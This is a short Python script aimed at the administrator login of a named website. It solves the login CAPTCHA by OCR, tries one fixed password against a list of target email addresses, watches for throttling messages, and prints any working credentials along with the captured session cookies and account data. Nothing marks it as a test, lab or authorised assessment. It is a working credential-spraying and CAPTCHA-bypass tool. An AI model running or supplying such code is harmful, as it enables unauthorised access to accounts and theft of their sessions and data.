import sys, time, json, random, requests, ocr3

BASE = "https://zhiliuai.org"
CAP = BASE + "/user/captcha/image?action=adminLogin"
LOG = BASE + "/admin/api/authentication/login"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"


def get_code(s, n=5):
    for _ in range(n):
        try:
            r = s.get(CAP, timeout=15)
        except Exception:
            time.sleep(0.8)
            continue
        if r.status_code == 200 and r.content[:8] == b"\x89PNG\r\n\x1a\n":
            open("/tmp/c.png", "wb").write(r.content)
            try:
                return ocr3.read("/tmp/c.png")[0]
            except Exception:
                pass
        time.sleep(0.8)
    return None


def one(email, pw):
    for t in range(2):
        s = requests.Session()
        s.headers.update({"User-Agent": UA, "Accept": "application/json, text/plain, */*",
                          "Referer": BASE + "/admin/authentication/login"})
        code = get_code(s)
        if not code:
            print(f"CAPFAIL {email}", flush=True)
            continue
        try:
            r = s.post(LOG, data={"email": email, "password": pw, "captcha": code}, timeout=20)
            j = r.json()
        except Exception as e:
            print(f"POSTERR {email} {type(e).__name__} {e}", flush=True)
            time.sleep(1.0)
            continue
        msg = str(j.get("msg", ""))
        print(f"R {email} | {r.status_code} | code={j.get('code')} msg={msg}", flush=True)
        if "验证码错误" in msg:
            continue
        if "频繁" in msg:
            print("THROTTLED", flush=True)
            return None
        if j.get("code") == 200:
            ck = "; ".join(f"{k}={v}" for k, v in s.cookies.get_dict().items())
            print(f"FOUND {email} {pw} COOKIE {ck}", flush=True)
            print("DATA " + json.dumps(j.get("data"), ensure_ascii=False)[:800], flush=True)
            return j
        return j
    return None


if __name__ == "__main__":
    targets = sys.argv[1:]
    ctl = f"nxs{random.randint(10**6,10**7)}@qq.com"
    print(f"CTL email={ctl}", flush=True)
    one(ctl, "x12345678")
    for e in targets:
        one(e, "qwerty!23Zx")
        time.sleep(1.2)
    print("DONE", flush=True)
